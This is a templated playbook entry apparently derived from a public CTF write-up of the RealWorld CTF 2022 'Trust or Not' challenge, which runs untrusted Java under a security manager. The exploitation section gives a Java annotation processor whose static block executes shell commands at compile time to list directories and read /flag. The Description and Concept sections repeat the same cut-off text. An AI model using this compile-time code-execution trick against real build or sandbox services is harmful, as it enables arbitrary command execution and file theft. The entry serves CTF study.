# Trust or Not

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CD0FF32A0DC415E8`
> Repository: perfectblue/ctf-writeups
> Original path: 2022/realworld-ctf-2022/securedjava/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/realworld-ctf-2022/securedjava/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2022
**Difficulty:** 

## Description

I just found a safe way to run untrusted Java code! nc {target_ip} 1337 The remote accepts a single java source file (Main.java) and a jar file (dep.jar), and does this:

## Concept

I just found a safe way to run untrusted Java code! nc {target_ip} 1337 The remote accepts a single java source file (Main.java) and a jar file (dep.jar), and does this:

## Objective

Reproduce the documented solution for Trust or Not and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

netcat, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
javac -cp dep.jar Main.java
java -cp .:dep.jar -Djava.security.manager -Djava.security.policy==/dev/null Main

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```java
package fun;

import javax.annotation.processing.*;
import javax.lang.model.element.*;
import java.util.*;

public class FunProcessor extends AbstractProcessor {
	static {
		try {
			byte[] b = new byte[10240];
			var n = Runtime.getRuntime().exec(new String[]{"sh", "-c", "ls -la /; ls -la; cat /flag"}).getInputStream().read(b);
			System.out.write(b);
		} catch (Exception e) { }
	}

	public boolean process(Set annotations, RoundEnvironment roundEnv)
	{
		return true;
	}
}
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2022/realworld-ctf-2022/securedjava/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/realworld-ctf-2022/securedjava/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
